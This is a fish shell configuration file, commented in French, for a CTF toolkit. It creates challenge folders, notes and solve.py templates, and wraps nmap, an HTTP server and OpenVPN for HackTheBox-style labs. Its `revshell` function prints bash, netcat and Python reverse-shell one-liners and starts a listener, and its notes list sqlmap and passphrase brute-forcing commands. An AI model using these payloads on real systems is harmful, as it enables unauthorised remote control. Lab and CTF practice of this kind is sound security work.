# ── Fonctions shell CTF (fish) ────────────────────────────────────────
# Compagnon en ligne de commande de l'appli web CTF Toolkit : crée la même
# arborescence ~/ctf/<ctf>/<catégorie>/<challenge>/{files,loot,scans,
# notes.md,solve.py}, consommée aussi bien par `ctf` ici que par le
# "Dashboard" de l'appli web — les deux sont interchangeables.
#
# Installation : ajoute dans ~/.config/fish/config.fish, dans le bloc
# `if status is-interactive`
#     source ~/ctf-toolkit/shell/ctf.fish
# (et place ctf_banner.py dans ~/.config/fish/, ou adapte le chemin
#  $__fish_config_dir/ctf_banner.py plus bas vers ~/ctf-toolkit/shell/).
#
# Fournit : ctf (nouveau challenge), view (ouvrir médias), serve (http.server),
# myip, revshell, htb (VPN .ovpn), scan (nmap).
# ── CTF ──────────────────────────────────────────────────
set -gx CTF_DIR ~/ctf
set -gx WORDLISTS /usr/share/seclists

# ctf : sélectionne des fichiers dans les Téléchargements (fzf multi),
# demande nom du CTF + catégorie + challenge, crée l'arborescence,
# copie/extrait les fichiers, analyse les binaires et prépare notes.md
# + solve.py, puis se place dans le dossier.
function ctf --description "Nouveau challenge CTF (sélection interactive)"
    set -l dl ~/Téléchargements
    # accent du thème actif (ff1f4b rouge / 2aa8ff bleu), réécrit par « theme-toggle »
    set -l accent (set_color (string replace -rf '^REDLINE_NEON\s*=\s*"rgba\(([0-9a-f]{6})' '$1' <~/.config/hypr/config/colors.lua | string sub -l 6))
    set -l reset (set_color normal)

    # 1. Fichiers (multi, du plus récent au plus ancien)
    set -l picked
    if type -q fzf
        set picked (command ls -t $dl 2>/dev/null | \
            fzf --multi --height=60% --reverse --prompt='Fichiers > ' \
                --header='TAB = sélection multiple · Entrée = valider · Échap = aucun' \
                --preview="file -- $dl/{}; echo; stat -c '%y   %s o' -- $dl/{}")
    else
        echo "fzf absent : indique les fichiers (séparés par un espace, relatifs à ~/Téléchargements)"
        read -l -P "$accent""Fichiers     $reset» " line
        set picked (string split ' ' -- $line)
    end
    set -l src
    for f in $picked
        test -n "$f"; and set -a src $dl/$f
    end

    # 2. Nom du CTF — propose par défaut le dernier CTF utilisé (Entrée = reprendre)
    set -l lastctf (find $CTF_DIR -mindepth 1 -maxdepth 1 -type d ! -name vpn -printf '%T@ %f\n' 2>/dev/null | sort -rn | head -1 | string replace -r '^\S+ ' '')
    set -l hintc ""
    test -n "$lastctf"; and set hintc "[$lastctf] "
    read -l -P "$accent""Nom du CTF   $reset» $hintc" ctfname
    test -z "$ctfname"; and set ctfname $lastctf
    set ctfname (string trim -- $ctfname | string replace -ra '[^A-Za-z0-9._-]+' -)
    test -z "$ctfname"; and set ctfname misc

    # 3. Catégorie — les plus récemment travaillées d'abord, puis les connues inutilisées
    set -l known pwn rev web crypto forensics stegano misc osint hardware blockchain
    set -l cats (find $CTF_DIR -mindepth 2 -maxdepth 2 -type d -not -path "$CTF_DIR/vpn/*" -printf '%T@ %f\n' 2>/dev/null | sort -rn | awk '!seen[$2]++{print $2}')
    for k in $known
        contains -- $k $cats; or set -a cats $k
    end
    set -l cat
    if type -q fzf
        set cat (printf '%s\n' $cats | fzf --height=40% --reverse \
            --prompt='Catégorie > ' --print-query \
            --header='filtre une catégorie ou tape la tienne, puis Entrée' | tail -1)
    end
    test -z "$cat"; and read -l -P "$accent""Catégorie    $reset» " cat
    set cat (string trim -- $cat | string replace -ra '[^A-Za-z0-9._-]+' -)
    test -z "$cat"; and set cat misc

    # 4. Nom du challenge (défaut : 1er fichier sans extension)
    set -l defchall
    test -n "$src[1]"; and set defchall (string replace -r '\.[^.]*$' '' (basename $src[1]))
    set -l hint ""
    test -n "$defchall"; and set hint "[$defchall] "
    read -l -P "$accent""Challenge    $reset» $hint" chall
    test -z "$chall"; and set chall $defchall
    test -z "$chall"; and set chall (date +%H%M%S)
    set chall (string trim -- $chall | string replace -ra '[^A-Za-z0-9._-]+' -)

    # 5. Arborescence  ~/ctf/<ctf>/<catégorie>/<challenge>
    set -l dir $CTF_DIR/$ctfname/$cat/$chall
    mkdir -p $dir/files $dir/loot $dir/scans

    # 6. Copie + extraction des archives
    for f in $src
        test -f $f; or continue
        cp -n -- $f $dir/files/ 2>/dev/null
        set -l dest $dir/files/(basename $f)
        switch (string lower (basename $f))
            case '*.zip'
                unzip -n -q -- $dest -d $dir/files/ 2>/dev/null
            case '*.tar.gz' '*.tgz' '*.tar' '*.tar.xz' '*.tar.bz2' '*.tbz2'
                tar xf $dest -C $dir/files/ 2>/dev/null
            case '*.gz'
                gunzip -k -- $dest 2>/dev/null
            case '*.7z'
                7z x -y -o$dir/files/ -- $dest >/dev/null 2>&1
            case '*.rar'
                type -q unrar; and unrar x -o+ -- $dest $dir/files/ >/dev/null 2>&1
        end
    end

    # 7. Analyse auto -> scans/recon.txt, repère le binaire principal
    set -l bin
    set -l recon $dir/scans/recon.txt
    begin
        echo "# Recon $ctfname / $cat / $chall   ("(date)")"
        echo
        for f in $dir/files/*
            test -f $f; or continue
            echo "── "(basename $f)" ──"
            set -l ft (file -b -- $f)
            echo $ft
            if string match -qr 'ELF' -- $ft
                chmod +x $f 2>/dev/null
                test -z "$bin"; and set bin $f
                type -q checksec; and checksec --no-banner --no-warnings file $f </dev/null 2>/dev/null
            end
            echo
        end
    end </dev/null | tee $recon

    # 8. notes.md — en-tête commun
    set -l N $dir/notes.md
    if not test -f $N
        begin
            printf "# %s — %s / %s\n\n" $chall $ctfname $cat
            printf "%s\n" "- Date : "(date +%F) "- Catégorie : $cat" "- Flag :" ""
            printf "## Fichiers\n\n"
            for f in $dir/files/*
                test -f $f; and printf "%s\n" "- `"(basename $f)"` — "(file -b -- $f)
            end
            printf "\n"
        end > $N
    end

    # 9. Préparation spécifique à la catégorie
    switch $cat

    case pwn
        set -l libc (find $dir/files -maxdepth 1 -name 'libc*.so*' 2>/dev/null | head -1)
        begin
            echo "## Pistes pwn"
            echo ""
            test -n "$bin";  and echo "Binaire : ./files/"(basename $bin)
            test -n "$libc"; and echo "libc    : ./files/"(basename $libc)
            echo ""
            echo "- checksec : voir scans/recon.txt (NX, PIE, canary, RELRO)"
            echo "- cyclic 200 / cyclic -l 0x... pour l'offset ; gdb ./files/<bin> (pwndbg)"
            echo "- ROPgadget --binary ./files/<bin> | grep ...   ;   one_gadget ./files/libc.so.6"
            echo "- ./solve.py        (local)"
            echo "- ./solve.py REMOTE (serveur)"
        end >> $N
        set -l binline "# exe = ELF('./files/CHALL')"
        test -n "$bin"; and set binline "exe = ELF('./files/"(basename $bin)"')"
        begin
            echo "#!/usr/bin/env python3"
            echo "from pwn import *"
            echo ""
            echo "$binline"
            test -n "$libc"; and echo "libc = ELF('./files/"(basename $libc)"')"
            test -n "$bin"; and echo "context.binary = exe"; or echo "# context.binary = exe"
            echo "context.log_level = 'info'"
            echo ""
            echo "def conn():"
            echo "    if args.REMOTE:"
            echo "        return remote('HOST', 1337)"
            echo "    return process(exe.path)"
            echo ""
            echo "io = conn()"
            echo ""
            echo "io.interactive()"
        end > $dir/solve.py
        chmod +x $dir/solve.py

    case rev
        begin
            echo "## Pistes reverse (pas de distant)"
            echo ""
            test -n "$bin"; and echo "Binaire : ./files/"(basename $bin)"  (strings → scans/strings.txt)"
            echo ""
            echo "- ghidra &                         # décompilation (importer le binaire)"
            echo "- r2 -AA ./files/<bin>             # (ou rizin) ; aaa ; pdf @ main"
            echo "- objdump -d -M intel ./files/<bin> | less"
            echo "- gdb ./files/<bin>                # pwndbg"
        end >> $N
        test -n "$bin"; and strings -n 8 $bin > $dir/scans/strings.txt 2>/dev/null
        set -l binline "# exe = ELF('./files/CHALL')"
        test -n "$bin"; and set binline "exe = ELF('./files/"(basename $bin)"')"
        begin
            echo "#!/usr/bin/env python3"
            echo "from pwn import *   # analyse dynamique locale (pas de distant)"
            echo ""
            echo "$binline"
            echo "# io = process(exe.path)"
            echo "# io = gdb.debug(exe.path)"
        end > $dir/solve.py
        chmod +x $dir/solve.py

    case web
        begin
            echo "## Pistes web"
            echo ""
            echo "URL = (à remplir)"
            echo ""
            echo "- curl -sS -I <url>                      # en-têtes / techno"
            echo "- ffuf -u <url>/FUZZ -w <wordlist>       # fuzzing de chemins"
            echo "- gobuster dir -u <url> -w <wordlist>    # (ou feroxbuster -u <url>)"
            echo "- sqlmap -u '<url>?id=1' --batch         # injection SQL"
            echo "- ./recon.sh <url>   ;   python solve.py"
        end >> $N
        begin
            echo "#!/usr/bin/env bash"
            echo "set -euo pipefail"
            echo 'URL="${1:?usage: ./recon.sh http://cible}"'
            echo 'WL="/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt"'
            echo 'echo "[*] en-têtes"; curl -sS -I "$URL" || true'
            echo 'echo "[*] fuzzing → scans/ffuf.json"'
            echo 'ffuf -u "$URL/FUZZ" -w "$WL" -mc 200,204,301,302,307,401,403 -o scans/ffuf.json 2>/dev/null || true'
        end > $dir/recon.sh
        chmod +x $dir/recon.sh
        begin
            echo "#!/usr/bin/env python3"
            echo "import requests"
            echo ""
            echo "URL = 'http://CIBLE'"
            echo "s = requests.Session()"
            echo "r = s.get(URL)"
            echo "print(r.status_code)"
            echo "print(r.text[:800])"
        end > $dir/solve.py
        chmod +x $dir/solve.py

    case crypto
        begin
            echo "## Pistes crypto"
            echo ""
            echo "Certains chall crypto sont distants (netcat) → décommente REMOTE dans solve.py."
            echo ""
            echo "- python solve.py        (local)   ;   python solve.py REMOTE (serveur)"
            echo "- RSA : factordb / outils RSA   ;   openssl pour (dé)chiffrer, base64"
            echo "- hash : hashid <h> puis john / hashcat"
            echo "- pip install pycryptodome gmpy2 sympy   # non installés par défaut"
        end >> $N
        begin
            echo "#!/usr/bin/env python3"
            echo "from pwn import *   # remote(), xor(), base64 helpers…"
            echo "# from Crypto.Util.number import long_to_bytes, bytes_to_long  # pip install pycryptodome"
            echo ""
            echo "context.log_level = 'info'"
            echo ""
            echo "def conn():"
            echo "    return remote('HOST', 1337)"
            echo ""
            echo "# io = conn()"
            echo "# io.interactive()"
        end > $dir/solve.py
        chmod +x $dir/solve.py

    case forensics
        begin
            echo "## Pistes forensics (pas de distant)"
            echo ""
            echo "Auto dans scans/ : <fichier>.exif / .strings / .binwalk."
            echo ""
            echo "- binwalk -e <f>                     # carving (fichiers imbriqués)"
            echo "- pcap    : tshark -r <f> -q -z io,phs   ;   wireshark <f>"
            echo "- mémoire : vol -f <f> windows.info      # Volatility3"
            echo "- disque  : monter en lecture seule et parcourir"
        end >> $N
        for f in $dir/files/*
            test -f $f; or continue
            set -l b (basename $f)
            exiftool $f > $dir/scans/$b.exif.txt 2>/dev/null
            strings -n 8 $f > $dir/scans/$b.strings.txt 2>/dev/null
            type -q binwalk; and binwalk $f > $dir/scans/$b.binwalk.txt 2>/dev/null
            switch (file -b --mime-type -- $f)
                case '*pcap*' 'application/vnd.tcpdump.pcap'
                    printf "%s\n" "- `$b` : PCAP → tshark -r ./files/$b -q -z io,phs" >> $N
            end
        end

    case stegano
        begin
            echo "## Pistes stegano (pas de distant)"
            echo ""
            echo "Auto dans scans/ : <fichier>.exif / .strings / .binwalk (+ QR / spectrogramme selon le média)."
            echo ""
            echo "- binwalk -e <f>                                  # extraire fichiers imbriqués"
            echo "- steghide extract -sf <f>                        # passphrase (vide = Entrée)"
            echo "- stegseek <f> /usr/share/wordlists/rockyou.txt   # bruteforce passphrase steghide"
            echo ""
        end >> $N
        for f in $dir/files/*
            test -f $f; or continue
            set -l b (basename $f)
            exiftool $f > $dir/scans/$b.exif.txt 2>/dev/null
            strings -n 8 $f > $dir/scans/$b.strings.txt 2>/dev/null
            type -q binwalk; and binwalk $f > $dir/scans/$b.binwalk.txt 2>/dev/null
            switch (file -b --mime-type -- $f)
                case 'image/*'
                    type -q zbarimg; and zbarimg -q $f > $dir/scans/$b.qr.txt 2>/dev/null
                    printf "%s\n" "- `$b` (image) : exif→scans/$b.exif.txt ; QR→scans/$b.qr.txt ; LSB → convert ./files/$b -separate scans/$b.plan%d.png" >> $N
                case 'audio/*'
                    type -q ffmpeg; and ffmpeg -nostdin -y -i $f -lavfi showspectrumpic=s=1200x600 $dir/scans/$b.spectro.png >/dev/null 2>&1
                    printf "%s\n" "- `$b` (audio) : SPECTROGRAMME→scans/$b.spectro.png (à regarder) ; steghide extract -sf ./files/$b" >> $N
                case 'video/*'
                    printf "%s\n" "- `$b` (vidéo) : frames→ ffmpeg -i ./files/$b scans/$b.frame_%04d.png ; audio→ ffmpeg -i ./files/$b scans/$b.audio.wav (puis spectrogramme)" >> $N
                case '*'
                    printf "%s\n" "- `$b` : exiftool / binwalk / strings → scans/" >> $N
            end
        end

    case '*'
        begin
            echo "## Pistes"
            echo ""
            echo "- file / binwalk / strings / exiftool → voir scans/recon.txt"
            echo "- solve.py : script Python libre (pwntools dispo)"
        end >> $N
        begin
            echo "#!/usr/bin/env python3"
            echo "from pwn import *   # dispo si besoin"
            echo ""
            echo "# à toi de jouer"
        end > $dir/solve.py
        chmod +x $dir/solve.py

    end

    # 10. on s'installe
    cd $dir
    clear
    python3 -I $__fish_config_dir/ctf_banner.py $cat $ctfname
    echo $accent"[+] "$reset"challenge prêt → $dir"
    test -n "$bin"; and echo $accent"[+] "$reset"binaire : "(basename $bin)
    ls
end

# view [fichiers...] : ouvre image/audio/vidéo avec le bon outil.
# Sans argument : tous les médias de ./files. Audio → lecture + spectrogramme.
function view --description "Ouvrir les médias d'un challenge (image/audio/vidéo)"
    set -l targets $argv
    test -z "$targets[1]"; and set targets files/*
    for f in $targets
        test -f $f; or continue
        set -l mime (file -b --mime-type -- $f 2>/dev/null)
        switch $mime
            case 'image/*'
                if type -q qview
                    qview $f >/dev/null 2>&1 &
                else
                    xdg-open $f >/dev/null 2>&1 &
                end
            case 'audio/*'
                if type -q audacity
                    audacity $f >/dev/null 2>&1 &
                else
                    # pas d'Audacity : spectrogramme + lecture ffplay
                    set -l spec scans/(basename $f).spectro.png
                    if not test -f $spec; and type -q ffmpeg
                        mkdir -p scans
                        ffmpeg -nostdin -y -i $f -lavfi showspectrumpic=s=1200x600 $spec >/dev/null 2>&1
                    end
                    if test -f $spec
                        if type -q qview
                            qview $spec >/dev/null 2>&1 &
                        else
                            xdg-open $spec >/dev/null 2>&1 &
                        end
                    end
                    type -q ffplay; and ffplay -autoexit -nodisp $f >/dev/null 2>&1 &
                end
            case 'video/*'
                if type -q ffplay
                    ffplay -autoexit $f >/dev/null 2>&1 &
                else
                    xdg-open $f >/dev/null 2>&1 &
                end
            case '*'
                xdg-open $f >/dev/null 2>&1 &
        end
        echo (set_color ff1f4b)"[view] "(set_color normal)$mime" → "(basename $f)
    end
end

# serve [port] : serveur HTTP rapide dans le dossier courant
function serve --description "Serveur HTTP dans le dossier courant"
    set -l port (test -n "$argv[1]"; and echo $argv[1]; or echo 8000)
    echo (set_color ff1f4b)"[+] "(set_color normal)"http://"(myip)":$port"
    python3 -m http.server $port
end

# myip : IP du VPN si tun0 est monté, sinon IP locale
function myip --description "IP tun0 (VPN) ou locale"
    if ip link show tun0 >/dev/null 2>&1
        ip -4 -o addr show tun0 | awk '{print $4}' | cut -d/ -f1
    else
        ip -4 route get 1.1.1.1 | awk '{for(i=1;i<=NF;i++) if($i=="src") print $(i+1)}'
    end
end

# revshell [port] : affiche des one-liners et lance l'écoute
function revshell --description "Reverse shell listener + payloads"
    set -l port (test -n "$argv[1]"; and echo $argv[1]; or echo 4444)
    set -l ip (myip)
    set_color ff1f4b; echo "── payloads ($ip:$port) ──"; set_color normal
    echo "bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'"
    echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc $ip $port >/tmp/f"
    echo "python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"$ip\",$port));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"bash\")'"
    set_color ff1f4b; echo "── listening ──"; set_color normal
    if type -q rlwrap
        rlwrap -cAr nc -lvnp $port
    else
        nc -lvnp $port
    end
end

# htb <fichier.ovpn> : connexion VPN HackTheBox / TryHackMe
function htb --description "Connexion VPN (.ovpn)"
    set -l conf $argv[1]
    test -z "$conf"; and set conf (ls -t ~/ctf/vpn/*.ovpn 2>/dev/null | head -1)
    if test -z "$conf"
        echo "Usage : htb fichier.ovpn (ou place tes .ovpn dans ~/ctf/vpn/)"
        return 1
    end
    sudo openvpn --config $conf
end

# nmap rapide, résultats rangés dans ./scans
function scan --description "nmap complet sur une cible"
    mkdir -p scans
    sudo nmap -sC -sV -p- --min-rate 3000 -oA scans/(string replace -a . _ $argv[1]) $argv
end

# ── Appli web CTF Toolkit ───────────────────────────────────────────────
# Dossier du dépôt (résolu depuis ce fichier -- pas de chemin en dur).
set -gx CTF_TOOLKIT_DIR (realpath (dirname (status --current-filename))/..)

function ctfweb --description "Lance l'appli web CTF Toolkit en arrière-plan"
    $CTF_TOOLKIT_DIR/scripts/start.sh
end

function ctfwebstop --description "Arrête l'appli web CTF Toolkit"
    $CTF_TOOLKIT_DIR/scripts/stop.sh
end

# ctfw : se place dans le challenge actuellement sélectionné dans l'appli web
function ctfw --description "cd vers le challenge actif dans l'appli web"
    set -l f ~/.local/state/ctf-toolkit/current.json
    if not test -f $f
        echo "Aucun challenge sélectionné dans l'appli web pour l'instant."
        return 1
    end
    set -l dir (python3 -c "import json,sys; print(json.load(open(sys.argv[1])).get('dir',''))" $f 2>/dev/null)
    if test -z "$dir" -o ! -d "$dir"
        echo "Challenge sélectionné introuvable sur le disque."
        return 1
    end
    cd $dir
end
